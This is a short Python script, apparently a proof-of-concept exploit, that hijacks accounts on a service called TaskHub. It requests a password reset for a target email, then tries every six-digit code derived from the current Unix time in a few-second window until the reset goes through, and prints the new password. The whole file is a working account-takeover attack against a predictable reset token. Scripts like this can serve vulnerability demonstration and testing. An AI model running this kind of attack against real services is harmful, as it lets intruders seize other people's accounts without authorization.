"""Takes over an account through TaskHub's clock-based reset code."""
import sys
import time

import httpx

API = "http://api:8000"
email, new_password = sys.argv[1], sys.argv[2]

httpx.post(f"{API}/api/password-reset/request", json={"email": email})
now = int(time.time())
for t in range(now - 5, now + 6):
    code = f"{t % 1000000:06d}"
    r = httpx.post(f"{API}/api/password-reset/confirm",
                   json={"email": email, "code": code, "password": new_password})
    print(code, r.status_code)
    if r.status_code == 200:
        print(f"password of {email} is now {new_password!r}")
        break
